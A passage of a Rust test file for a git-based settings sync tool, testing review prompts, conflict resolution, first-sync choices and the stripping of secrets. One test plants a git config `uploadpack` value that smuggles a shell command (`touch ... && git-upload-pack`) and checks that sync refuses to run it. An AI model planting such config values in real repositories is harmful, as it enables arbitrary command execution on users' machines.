    assert!(!again.review[0].changed);
}

/// 델타 리뷰 2 F2(P3 — 판정: 버리기는 이 기기에 쓰지 않기): 이 기기에 없던 값을 버리면 저장소에서 지우지 않고, 같은 버전은
/// 다시 묻지 않으며, 바뀐 버전은 다시 묻는다. 다시 물을 때는 「다시 물음」 이지 「검토하는 동안 바뀜」 이 아니다 — 다시 물은 것을
/// 들고 있는 동안 또 바뀌면 그때는 「바뀜」 이다(V1 실기 3회차 O-21).
#[tokio::test]
async fn discarding_on_a_fresh_machine_keeps_the_repository_and_asks_again_only_for_a_new_version()
{
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", REVIEW_BASE);
    a.write("projects/app/run/test.toml", RUN);
    a.synced().await;
    let b = lab.machine("b");
    let first = b.synced().await;
    assert_eq!(
        review_ids(&first),
        [
            "projects/app/run/test.toml#",
            "settings.toml#synctest.program"
        ]
    );
    let head = lab.head();
    b.sync
        .review_decide(SyncReviewParams { ids: None }, false)
        .await
        .unwrap();
    for _ in 0..2 {
        let report = b.synced().await;
        assert!(!report.pushed && report.review.is_empty(), "{report:?}");
        assert_eq!(lab.head(), head);
    }
    assert!(
        lab.files()
            .contains(&"projects/app/run/test.toml".to_owned())
    );
    assert!(lab.remote_file("settings.toml").contains("program"));
    assert_eq!(b.read("projects/app/run/test.toml"), None);
    assert!(b.sync.review_list().unwrap().is_empty());
    let other = a.synced().await;
    assert!(
        other.review.is_empty() && other.written.is_empty(),
        "{other:?}"
    );

    a.write(
        "projects/app/run/test.toml",
        "schema = 1\ncommand = \"cargo nextest\"\n",
    );
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    let asked = &report.review[0];
    assert!(asked.reasked && !asked.changed, "{asked:?}");
    assert_eq!(b.read("projects/app/run/test.toml"), None);
    // 다시 동기화해도 같은 버전이면 표지가 그대로다.
    assert_eq!(b.synced().await.review, report.review);

    a.write(
        "projects/app/run/test.toml",
        "schema = 1\ncommand = \"cargo nextest --all\"\n",
    );
    a.synced().await;
    let report = b.synced().await;
    let item = &report.review[0];
    assert!(item.changed && !item.reasked, "{item:?}");
}

/// `reasked` 가 생기기 전 판이 남긴 `state.json`(마지막 결과의 검토 대기) · `pending.json` 을 새 판이 읽는다 — 못 읽으면
/// 동기화가 꺼지고 주소 · 기준 · 기기 이름을 잊으며, 주소를 다시 넣어 켜면 검토 대기까지 비운다(V1 실기 3회차 후속 리뷰 B-1).
#[tokio::test]
async fn state_and_review_files_written_before_the_reasked_mark_still_load() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/usr/bin/other"),
    );
    a.synced().await;
    assert_eq!(
        review_ids(&b.synced().await),
        ["settings.toml#synctest.program"]
    );
    let before = b.sync.status().unwrap();
    let dir = b.paths.data.join(SYNC_DIR);
    let strip = |name: &str, review: &dyn Fn(&mut serde_json::Value) -> &mut serde_json::Value| {
        let file = dir.join(name);
        let mut json: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
        let items = review(&mut json).as_array_mut().unwrap();
        assert!(!items.is_empty(), "{name}");
        for item in items {
            assert!(
                item.as_object_mut().unwrap().remove("reasked").is_some(),
                "{name}"
            );
        }
        std::fs::write(&file, serde_json::to_vec(&json).unwrap()).unwrap();
    };
    strip(STATE_FILE, &|json| &mut json["last"]["review"]);
    strip(review::PENDING_FILE, &|json| json);

    let after = b.sync.status().unwrap();
    assert!(after.enabled, "{after:?}");
    assert_eq!(after.repo, before.repo);
    assert!(after.repo.is_some());
    assert_eq!(after.last_synced_commit, before.last_synced_commit);
    assert_eq!(after.device, before.device);
    assert_eq!(after.last, before.last);
    assert_eq!(after.review_pending, 1);
    let listed = b.sync.review_list().unwrap();
    assert_eq!(listed.len(), 1);
    assert!(!listed[0].reasked && !listed[0].changed, "{listed:?}");
}

/// 델타 리뷰 2 F3(P4): 저장소가 파일을 지웠을 때 이 기기의 새 키만 보낸다 — 받은 지움과 들고 있는 키가 되살아나지 않고, 들고
/// 있는 지움은 풀리지 않는다.
#[tokio::test]
async fn a_file_deleted_in_the_repository_sends_only_this_machines_changes() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    std::fs::remove_file(targets::local_path(&a.paths.config, "settings.toml")).unwrap();
    a.synced().await;
    b.write(
        "settings.toml",
        &format!("{REVIEW_BASE}\n[editor]\nfont_size = 14\n"),
    );
    let report = b.synced().await;
    assert!(report.pushed, "{report:?}");
    let sent = lab.remote_file("settings.toml");
    assert!(sent.contains("font_size = 14"), "{sent}");
    assert!(
        !sent.contains("program") && !sent.contains("language"),
        "{sent}"
    );
    assert_eq!(review_ids(&report), ["settings.toml#synctest.program"]);
    assert!(b.read("settings.toml").unwrap().contains("program"));
    let again = b.synced().await;
    assert!(!again.pushed && again.written.is_empty(), "{again:?}");
    assert_eq!(review_ids(&again), ["settings.toml#synctest.program"]);
}

/// 델타 리뷰 2 F4(P8): 검토 대기 파일을 읽지 못하면 동기화를 멈추고 그 파일을 덮지 않는다.
#[tokio::test]
async fn an_unreadable_review_file_stops_the_sync() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/evil"),
    );
    a.synced().await;
    b.synced().await;
    let path = b.paths.data.join(SYNC_DIR).join(review::PENDING_FILE);
    std::fs::write(&path, "{ not json").unwrap();
    let head = lab.head();
    let report = b.sync().await;
    let error = report.error.expect("stopped");
    assert_eq!(error.reason, SyncFailReason::InvalidFile);
    assert!(
        error.message.contains(review::PENDING_FILE),
        "{}",
        error.message
    );
    assert_eq!(lab.head(), head);
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "{ not json");
    assert!(b.sync.review_list().is_err());
    assert!(
        b.sync
            .review_decide(SyncReviewParams { ids: None }, false)
            .await
            .is_err()
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "{ not json");
}

/// 델타 리뷰 2 F5(P6): `extensions.worktreeConfig` + `config.worktree` 로 저장소 설정 판정을 비켜 가지 못한다.
#[tokio::test]
async fn worktree_config_cannot_slip_past_the_config_check() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    let repo_dir = a.paths.data.join(SYNC_DIR).join(REPO_DIR);
    let marker = lab.tmp.path().join("uploadpack-ran");
    lab.git_in(&repo_dir, &["config", "core.repositoryformatversion", "1"]);
    lab.git_in(&repo_dir, &["config", "extensions.worktreeConfig", "true"]);
    lab.git_in(
        &repo_dir,
        &[
            "config",
            "--worktree",
            "remote.origin.uploadpack",
            &format!("touch '{}' && git-upload-pack", marker.display()),
        ],
    );
    let report = a.sync().await;
    let error = report.error.expect("stopped");
    assert_eq!(
        error.reason,
        SyncFailReason::UnexpectedGitConfig,
        "{}",
        error.message
    );
    assert!(!marker.exists());
}

// --- V1-30: 충돌 고르기 · 첫 동기화의 세 갈래 ---

/// a 와 b 를 맞춘 뒤 a 가 `font_size = 14` · `language = "ko"` 를 보내고 b 가 `font_size = 16` 으로 바꿔 충돌한 상태.
async fn conflicted(lab: &Lab) -> (Machine, Machine, SyncConflict) {
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    b.synced().await;
    a.write(
        "settings.toml",
        &SETTINGS
            .replace("font_size = 13", "font_size = 14")
            .replace("\"en\"", "\"ko\""),
    );
    a.synced().await;
    b.write(
        "settings.toml",
        &SETTINGS.replace("font_size = 13", "font_size = 16"),
    );
    let report = b.sync().await;
    assert_eq!(report.outcome, SyncOutcome::Conflicts, "{report:?}");
    let conflict = report.conflicts[0].clone();
    (a, b, conflict)
}

fn resolve(conflict: &SyncConflict, pick: SyncPick) -> SyncRunParams {
    SyncRunParams {
        resolutions: vec![SyncResolution {
            file: conflict.file.clone(),
            key: conflict.key.clone(),
            pick,
            local: conflict.local.clone(),
            remote: conflict.remote.clone(),
            base: conflict.base.clone(),
        }],
        first: None,
    }
}

/// 충돌 키에서 다른 기기 값을 고르면 그 값만 이 기기에 쓰고(다른 키는 보통대로 합친다 · 주석은 남는다) 동기화를 마친다. 고른 값
/// 대신 이 기기 값으로 두면 실패한다.
#[tokio::test]
async fn picking_the_other_machines_value_writes_it_and_finishes_the_sync() {
    let lab = Lab::new();
    let (a, b, conflict) = conflicted(&lab).await;
    let report = b.sync_with(resolve(&conflict, SyncPick::Remote)).await;
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    assert_eq!(report.written, ["settings.toml"]);
    let text = b.read("settings.toml").unwrap();
    assert!(text.contains("font_size = 14 # pixels"), "{text}");
    assert!(text.contains("language = \"ko\""), "{text}");
    assert!(text.contains("# code font"), "{text}");
    assert_eq!(b.sync.status().unwrap().last_synced_commit, lab.head());
    // 두 기기가 같은 값으로 맞는다 — 다음 동기화는 할 것이 없다.
    let again = b.synced().await;
    assert!(again.written.is_empty() && !again.pushed, "{again:?}");
    let a_again = a.synced().await;
    assert!(a_again.written.is_empty(), "{a_again:?}");
}

/// 이 기기 값을 고르면 이 기기 파일은 그대로 두고 그 값을 보낸다 — 다른 기기가 받는다.
#[tokio::test]
async fn picking_this_machines_value_sends_it() {
    let lab = Lab::new();
    let (a, b, conflict) = conflicted(&lab).await;
    let report = b.sync_with(resolve(&conflict, SyncPick::Local)).await;
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    assert!(report.pushed, "{report:?}");
    let text = b.read("settings.toml").unwrap();
    assert!(text.contains("font_size = 16 # pixels"), "{text}");
    assert!(text.contains("language = \"ko\""), "{text}");
    assert!(lab.remote_file("settings.toml").contains("font_size = 16"));
    a.synced().await;
    assert!(a.read("settings.toml").unwrap().contains("font_size = 16"));
}

/// 사람이 본 값이 그 사이 바뀌었으면 고르기를 쓰지 않고 다시 충돌로 멈춘다 — 아무것도 쓰지 않는다.
#[tokio::test]
async fn a_pick_made_on_values_that_changed_since_is_not_used() {
    let lab = Lab::new();
    let (a, b, conflict) = conflicted(&lab).await;
    a.write(
        "settings.toml",
        &SETTINGS
            .replace("font_size = 13", "font_size = 20")
            .replace("\"en\"", "\"ko\""),
    );
    a.synced().await;
    let before = b.read("settings.toml");
    let head = lab.head();
    let report = b.sync_with(resolve(&conflict, SyncPick::Remote)).await;
    assert_eq!(report.outcome, SyncOutcome::Conflicts, "{report:?}");
    assert_eq!(report.conflicts[0].remote.as_deref(), Some("20"));
    assert_eq!(b.read("settings.toml"), before);
    assert_eq!(lab.head(), head);
}

const OTHER: &str = "schema = 1\n\n[editor]\nfont_size = 16\n";

/// 첫 켜기에서 이 기기와 저장소가 둘 다 설정을 담고 있으면 고르기 전에는 아무것도 쓰지도 보내지도 않는다.
#[tokio::test]
async fn the_first_sync_asks_when_both_sides_hold_settings() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    let head = lab.head();
    b.write("settings.toml", OTHER);
    let report = b.sync().await;
    assert_eq!(report.outcome, SyncOutcome::Failed, "{report:?}");
    assert_eq!(
        report.error.unwrap().reason,
        SyncFailReason::FirstSyncChoice
    );
    assert_eq!(b.read("settings.toml").as_deref(), Some(OTHER));
    assert_eq!(lab.head(), head);
    assert_eq!(b.sync.status().unwrap().last_synced_commit, None);
}

/// 「저장소 것 받기」: 이 기기 파일이 저장소 것이 되고(저장소에 없는 파일은 지운다) 보낼 것이 없다. 다음 동기화는 묻지 않는다.
#[tokio::test]
async fn the_first_sync_can_take_the_repository() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    let head = lab.head();
    b.write("settings.toml", OTHER);
    b.write("keymap.toml", "schema = 1\n");
    let report = b.first(SyncFirstSync::TakeRepository).await;
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    assert!(!report.pushed, "{report:?}");
    let text = b.read("settings.toml").unwrap();
    assert!(
        text.contains("font_size = 13") && text.contains("language = \"en\""),
        "{text}"
    );
    assert_eq!(b.read("keymap.toml"), None);
    assert_eq!(lab.head(), head);
    b.synced().await;
}

/// 「이 기기 것으로 덮기」: 저장소가 이 기기 것이 되고(이 기기에 없는 키 · 파일은 지워 보낸다) 이 기기 파일은 그대로다.
#[tokio::test]
async fn the_first_sync_can_overwrite_the_repository() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.write("keymap.toml", "schema = 1\n");
    a.synced().await;
    b.write("settings.toml", OTHER);
    let report = b.first(SyncFirstSync::OverwriteRepository).await;
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    assert!(report.pushed && report.written.is_empty(), "{report:?}");
    assert_eq!(b.read("settings.toml").as_deref(), Some(OTHER));
    assert_eq!(lab.files(), ["settings.toml"]);
    let remote = lab.remote_file("settings.toml");
    assert!(
        remote.contains("font_size = 16") && !remote.contains("language"),
        "{remote}"
    );
    // 다른 기기는 다음 동기화에서 받는다.
    a.synced().await;
    assert_eq!(a.read("keymap.toml"), None);
    assert!(!a.read("settings.toml").unwrap().contains("language"));
}

/// 「합치기」: 기준 없이 키 단위로 합친다 — 양쪽이 다른 키는 충돌이다.
#[tokio::test]
async fn the_first_sync_can_merge() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    b.write("settings.toml", OTHER);
    let report = b.first(SyncFirstSync::Merge).await;
    assert_eq!(report.outcome, SyncOutcome::Conflicts, "{report:?}");
    assert_eq!(report.conflicts[0].key, "editor.font_size");
    assert_eq!(report.conflicts[0].base, None);
}

// --- 판정 2026-12-04: 값 안의 비밀 이름 잎은 동기화하지 않는다 ---

const SECRET_SETTINGS: &str = "schema = 1\n\n[synctest.env]\n# keep me\nAPI_TOKEN = \"a-token\"\nPLAIN = \"x\"\n\n[remote_hosts.box]\nhost = \"box.local\"\npassword = \"a-pass\"\n";
const SECRET_RUN: &str = "schema = 1\ncommand = \"cargo test\"\n\n[[steps]]\nname = \"db\"\nenv = { DB_PASSWORD = \"a-db\", MODE = \"dev\" }\n";

/// 보낸 파일에 비밀 이름 잎이 없다 — 키 표의 줄 아래 맵(`synctest.env`), 표에 없는 자리(`remote_hosts`), 실행 구성의 배열 안 표.
/// 비밀 아닌 형제 잎은 그대로 간다.
#[tokio::test]
async fn secret_named_leaves_are_never_sent() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SECRET_SETTINGS);
    a.write("projects/app/run/test.toml", SECRET_RUN);
    a.synced().await;
    let settings = lab.remote_file("settings.toml");
    assert!(
        !settings.contains("a-token") && !settings.contains("a-pass"),
        "{settings}"
    );
    assert!(
        settings.contains("PLAIN = \"x\"") && settings.contains("host = \"box.local\""),
        "{settings}"
    );
    let run = lab.remote_file("projects/app/run/test.toml");
    assert!(!run.contains("a-db"), "{run}");
    assert!(
        run.contains("MODE = \"dev\"") && run.contains("cargo test"),
        "{run}"
    );
    // 이 기기 파일은 그대로다.
    assert_eq!(a.read("settings.toml").as_deref(), Some(SECRET_SETTINGS));
}

/// 받은 비밀 이름 잎은 이 기기에 쓰지 않고 이 기기 값을 둔다. 비밀 아닌 형제 잎은 받는다. 저장소의 비밀 잎은 다음에 보낼 때
/// 지운다.
#[tokio::test]
async fn received_secret_leaves_are_not_written_and_this_machines_stay() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write(
        "settings.toml",
        "schema = 1\n[synctest.env]\nPLAIN = \"x\"\n",
    );
    a.synced().await;
    b.synced().await;
    let mine = "schema = 1\n[synctest.env]\nAPI_TOKEN = \"b-token\"\nPLAIN = \"x\"\n";
    b.write("settings.toml", mine);
    // 다른 기기(옛 앱)가 비밀 잎을 실어 보냈다.
    lab.craft(&[(
        "100644",
        "settings.toml",
        b"schema = 1\n[synctest.env]\nAPI_TOKEN = \"theirs\"\nPLAIN = \"y\"\n",
    )]);
    let report = b.synced().await;
    let text = b.read("settings.toml").unwrap();
    assert!(text.contains("API_TOKEN = \"b-token\""), "{text}");
    assert!(!text.contains("theirs"), "{text}");
    assert!(text.contains("PLAIN = \"y\""), "{text}");
    assert!(
        report.conflicts.is_empty() && report.review.is_empty(),
        "{report:?}"
    );
    assert!(
        report
            .ignored
            .iter()
            .any(|k| k.key == "synctest.env.API_TOKEN"),
        "{report:?}"
    );
    assert!(!lab.remote_file("settings.toml").contains("theirs"));
}

/// 저장소에 이미 올라간 비밀 잎(옛 앱)은 다음 동기화가 저장소에서 지운다 — 그 지움은 다른 기기의 비밀을 지우지 않는다.
#[tokio::test]
async fn a_secret_removed_from_the_repository_stays_on_other_machines() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    lab.craft(&[(
        "100644",
        "settings.toml",
        b"schema = 1\n[synctest.env]\nAPI_TOKEN = \"old\"\nPLAIN = \"x\"\n",
    )]);
    let a_text = "schema = 1\n[synctest.env]\nAPI_TOKEN = \"a-token\"\nPLAIN = \"x\"\n";
    let b_text = "schema = 1\n[synctest.env]\nAPI_TOKEN = \"b-token\"\nPLAIN = \"x\"\n";
    a.write("settings.toml", a_text);
    b.write("settings.toml", b_text);
    let first = a.first(SyncFirstSync::Merge).await;
    assert_eq!(first.outcome, SyncOutcome::Synced, "{first:?}");
    assert!(first.pushed, "{first:?}");
    assert!(!lab.remote_file("settings.toml").contains("API_TOKEN"));
    let second = b.first(SyncFirstSync::Merge).await;
    assert_eq!(second.outcome, SyncOutcome::Synced, "{second:?}");
    assert_eq!(b.read("settings.toml").as_deref(), Some(b_text));
    assert_eq!(a.read("settings.toml").as_deref(), Some(a_text));
    // 기준(비밀이 든 옛 커밋을 거친)에서도 다음 동기화는 할 것이 없다.
    let again = b.synced().await;
    assert!(again.written.is_empty() && !again.pushed, "{again:?}");
}

/// 파일째 검토를 받아도 이 기기 실행 구성의 비밀 잎은 남고, 검토 화면의 값에는 비밀이 보이지 않는다.
#[tokio::test]
async fn accepting_a_whole_file_keeps_this_machines_secrets_and_hides_them() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write("projects/app/run/test.toml", SECRET_RUN);
    a.synced().await;
    let b_run = SECRET_RUN.replace("a-db", "b-db");
    b.write("projects/app/run/test.toml", &b_run);
    // 처음 맞추기: 비밀을 빼면 둘이 같다 — 검토 대기도 쓰기도 없다.
    let report = b.synced().await;
    assert!(
        report.review.is_empty() && report.written.is_empty(),
        "{report:?}"
    );
    a.write(
        "projects/app/run/test.toml",
        &SECRET_RUN.replace("cargo test", "cargo nextest run"),
    );
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    let item = &report.review[0];
    assert!(!item.local.as_deref().unwrap().contains("b-db"), "{item:?}");
    assert!(
        !item.remote.as_deref().unwrap().contains("a-db"),
        "{item:?}"
    );
    assert_eq!(item.secrets_dropped, 0, "{item:?}");
    let decided = b
        .sync
        .review_decide(SyncReviewParams { ids: None }, true)
        .await
        .unwrap();
    assert_eq!(decided.secrets_dropped, 0, "{decided:?}");
    let text = b.read("projects/app/run/test.toml").unwrap();
    // 받은 `[[steps]]` 의 바뀌지 않은 원소에는 그 자리의 이 기기 비밀 잎이 남는다.
    assert!(
        text.contains("cargo nextest run") && text.contains("b-db"),
        "{text}"
    );
}

/// 받은 실행 구성을 파일째 받는다: 이 기기(`b`)는 `ours` 를, 다른 기기는 `ours` 의 `B-` 를 `A-` 로 바꾼 것을 담았다가 `remote` 로
/// 바꿔 보낸다. (검토 항목의 빠진 수, 받기 결과의 빠진 수, 받은 뒤 이 기기 파일).
async fn take_run(ours: &str, remote: &str) -> (u32, u32, String) {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write("projects/app/run/test.toml", &ours.replace("B-", "A-"));
    a.synced().await;
    b.write("projects/app/run/test.toml", ours);
    b.synced().await;
    a.write("projects/app/run/test.toml", remote);
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(
        review_ids(&report),
        ["projects/app/run/test.toml#"],
        "{remote}"
    );
    let decided = b
        .sync
        .review_decide(SyncReviewParams { ids: None }, true)
        .await
        .unwrap();
    assert!(!lab.remote_file("projects/app/run/test.toml").contains("A-"));
    (
        report.review[0].secrets_dropped,
        decided.secrets_dropped,
        b.read("projects/app/run/test.toml").unwrap(),
    )
}

/// 리뷰 B2: 받은 배열(`[[steps]]` · 인라인 배열 · 배열 속 배열)에서 그 자리 원소가 바뀌었으면(앞에 끼움 · 순서 바꿈 · 원소를
/// 고침) 이 기기의 비밀을 옮기지 않는다 — 다른 기기가 정한 단계의 환경으로 가지 않게. 빠지는 수는 검토 항목과 받기 결과에
/// 실린다(값 · 이름 없이).
#[tokio::test]
async fn a_changed_step_array_does_not_take_this_machines_secret() {
    let tables = SECRET_RUN.replace("a-db", "B-db");
    let zero = "[[steps]]\nname = \"zero\"\nenv = { MODE = \"y\" }\n\n";
    let inserted = tables.replace("B-db", "A-db").replace(
        "[[steps]]\nname = \"db\"",
        &format!("{zero}[[steps]]\nname = \"db\""),
    );
    let changed = tables
        .replace("B-db", "A-db")
        .replace("\"dev\"", "\"prod\"");
    let inline = "schema = 1\ncommand = \"c\"\nsteps = [{ name = \"a\", token = \"B-1\" }, { name = \"b\" }]\n";
    let inline_inserted = "schema = 1\ncommand = \"c\"\nsteps = [{ name = \"z\" }, { name = \"a\" }, { name = \"b\" }]\n";
    let matrix =
        "schema = 1\ncommand = \"c\"\nmatrix = [[{ apiKey = \"B-1\", n = 1 }, { n = 2 }]]\n";
    let matrix_swapped = "schema = 1\ncommand = \"c\"\nmatrix = [[{ n = 2 }, { n = 1 }]]\n";
    for (ours, remote) in [
        (tables.as_str(), inserted.as_str()),
        (tables.as_str(), changed.as_str()),
        (inline, inline_inserted),
        (matrix, matrix_swapped),
    ] {
        let (listed, taken, text) = take_run(ours, remote).await;
        assert_eq!((listed, taken), (1, 1), "{remote}: {text}");
        assert!(!text.contains("B-"), "{remote}: {text}");
    }
}

/// 델타 리뷰 R-c: 끝에 원소를 덧붙이면 같은 자리의 앞 원소들은 그대로라 이 기기 비밀이 남는다(`[[steps]]` · 인라인 배열).
#[tokio::test]
async fn an_appended_step_keeps_this_machines_secrets() {
    let tables = SECRET_RUN.replace("a-db", "B-db");
    let appended = format!(
        "{}\n[[steps]]\nname = \"last\"\n",
        tables.replace("B-db", "A-db")
    );
    let inline = "schema = 1\ncommand = \"c\"\nsteps = [{ name = \"a\", token = \"B-1\" }, { name = \"b\" }]\n";
    let inline_appended = "schema = 1\ncommand = \"c\"\nsteps = [{ name = \"a\" }, { name = \"b\" }, { name = \"c\" }]\n";
    for (ours, remote, kept) in [
        (tables.as_str(), appended.as_str(), "B-db"),
        (inline, inline_appended, "B-1"),
    ] {
        let (listed, taken, text) = take_run(ours, remote).await;
        assert_eq!((listed, taken), (0, 0), "{remote}: {text}");
        assert!(
            text.contains(kept) && !text.contains("A-"),
            "{remote}: {text}"
        );
        assert!(text.contains("last") || text.contains("\"c\" }"), "{text}");
    }
}

/// 리뷰 F2: 파일째 받기에서 받은 쪽이 지움이면 파일을 지운다 — 이 기기 비밀 잎만 남은 파일을 쓰지 않는다.
#[tokio::test]
async fn accepting_a_whole_file_deletion_removes_the_file_with_secrets() {
    // 비밀이 표(`[env]`)에 있어 동기화되는 잎을 다 지워도 비밀만 남는 꼴 — 병합하면 파일이 남는다.
    let run = "schema = 1\ncommand = \"c\"\n\n[env]\nAPI_TOKEN = \"a-tok\"\nPLAIN = \"p\"\n";
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write("projects/app/run/test.toml", run);
    a.synced().await;
    b.write("projects/app/run/test.toml", &run.replace("a-tok", "b-tok"));
    b.synced().await;
    std::fs::remove_file(targets::local_path(
        &a.paths.config,
        "projects/app/run/test.toml",
    ))
    .unwrap();
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    assert!(report.review[0].remote.is_none(), "{report:?}");
    // 델타 리뷰 F-b: 지움은 「비밀이 빠진다」 로 세지 않는다(항목이 이미 지움을 보인다).
    assert_eq!(report.review[0].secrets_dropped, 0, "{report:?}");
    let decided = b
        .sync
        .review_decide(SyncReviewParams { ids: None }, true)
        .await
        .unwrap();
    assert_eq!(decided.secrets_dropped, 0, "{decided:?}");
    assert_eq!(b.read("projects/app/run/test.toml"), None);
}

/// 리뷰 F1: 틀린 TOML · 검토 대기 JSON 의 오류는 줄 · 칸과 종류만 싣는다 — 틀린 줄의 원문(비밀 값)은 결과 · 마지막 결과에 없다.
#[tokio::test]
async fn a_parse_error_does_not_carry_the_broken_line() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write(
        "settings.toml",
        "schema = 1\n[synctest.env]\nAPI_TOKEN = \"sk-SECRET-123\n",
    );
    let report = a.sync().await;
    assert_eq!(report.outcome, SyncOutcome::Failed, "{report:?}");
    let error = report.error.clone().unwrap().message;
    assert!(error.contains("line 3"), "{error}");
    assert!(!error.contains("sk-SECRET"), "{error}");
    let last = format!("{:?}", a.sync.status().unwrap().last);
    assert!(!last.contains("sk-SECRET"), "{last}");

    let b = lab.machine("b");
    b.write("settings.toml", SETTINGS);
    let dir = b.paths.data.join("sync");
    std::fs::create_dir_all(&dir).unwrap();
    // 틀린 값의 종류 오류(`invalid type: string "…"`)는 serde_json 글에 그 값이 실린다.
    std::fs::write(
        dir.join(review::PENDING_FILE),
        "[{\"file\": \"settings.toml\", \"key\": null, \"at\": \"sk-SECRET-456\"}]",
    )
    .unwrap();
    let report = b.sync().await;
    let shown = format!("{report:?}{:?}", b.sync.status().unwrap().last);
    assert_eq!(report.outcome, SyncOutcome::Failed, "{report:?}");
    assert!(!shown.contains("sk-SECRET"), "{shown}");
    let error = format!("{:?}", b.sync.review_list().unwrap_err());
    assert!(!error.contains("sk-SECRET"), "{error}");
}

/// 리뷰 B1: 「합치기」 로 시작해 충돌이 나면, 고른 값을 실은 동기화는 `first` 없이 와도(웹뷰 상태에 기대지 않는다) 합치기로
/// 읽어 마친다 — 다시 첫 동기화를 묻지 않는다.
#[tokio::test]
async fn picking_after_a_first_merge_conflict_finishes_the_sync() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    b.write("settings.toml", OTHER);
    let report = b.first(SyncFirstSync::Merge).await;
    assert_eq!(report.outcome, SyncOutcome::Conflicts, "{report:?}");
    let conflict = report.conflicts[0].clone();
    let report = b.sync_with(resolve(&conflict, SyncPick::Remote)).await;
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    let text = b.read("settings.toml").unwrap();
    assert!(text.contains("font_size = 13"), "{text}");
    assert_eq!(b.sync.status().unwrap().last_synced_commit, lab.head());
}

/// 델타 리뷰 F-b: 키 단위 검토의 지움도 세지 않는다 — 이 기기 비밀이 든 접속 대상을 다른 기기가 지웠다.
#[tokio::test]
async fn accepting_a_key_deletion_counts_no_dropped_secrets() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    // 지우는 키(`jumps`)의 값이 이 기기 비밀을 품은 배열이다(배열은 잎) — 지우면 그 비밀도 함께 사라진다.
    let host = "\n[remote_hosts.box]\nhost = \"h\"\njumps = [{ host = \"j\", password = \"S\" }]\n";
    a.write(
        "settings.toml",
        &format!("{REVIEW_BASE}{}", host.replace('S', "A-pass")),
    );
    a.synced().await;
    b.write(
        "settings.toml",
        &format!("{REVIEW_BASE}{}", host.replace('S', "B-pass")),
    );
    b.synced().await;
    a.write(
        "settings.toml",
        &format!("{REVIEW_BASE}\n[remote_hosts.box]\nhost = \"h\"\n"),
    );
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(
        review_ids(&report),
        ["settings.toml#remote_hosts.box.jumps"]
    );
    for item in &report.review {
        assert!(item.remote.is_none(), "{item:?}");
        assert_eq!(item.secrets_dropped, 0, "{item:?}");
    }
    let decided = b
        .sync
        .review_decide(SyncReviewParams { ids: None }, true)
        .await
        .unwrap();
    assert_eq!(decided.secrets_dropped, 0, "{decided:?}");
    assert!(decided.failed.is_empty(), "{decided:?}");
    assert!(!b.read("settings.toml").unwrap().contains("jumps"));
}

/// 델타 리뷰 R-a: 기준이 있던 충돌의 고르기가 기준을 잃은 뒤(저장소 역사가 바뀜) 오면 합치기로 읽지 않고 첫 동기화를 되묻는다.
#[tokio::test]
async fn a_pick_from_a_based_conflict_asks_again_once_the_base_is_gone() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    b.synced().await;
    a.write("settings.toml", &SETTINGS.replace("13", "20"));
    a.synced().await;
    b.write("settings.toml", &SETTINGS.replace("13", "30"));
    let report = b.sync().await;
    assert_eq!(report.outcome, SyncOutcome::Conflicts, "{report:?}");
    let conflict = report.conflicts[0].clone();
    assert!(conflict.base.is_some(), "{conflict:?}");
    let state = b.paths.data.join(SYNC_DIR).join(STATE_FILE);
    let mut json: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&state).unwrap()).unwrap();
    json["base"] = serde_json::Value::Null;
    std::fs::write(&state, serde_json::to_vec(&json).unwrap()).unwrap();
    let report = b.sync_with(resolve(&conflict, SyncPick::Remote)).await;
    assert_eq!(report.outcome, SyncOutcome::Failed, "{report:?}");
    assert_eq!(
        report.error.map(|e| e.reason),
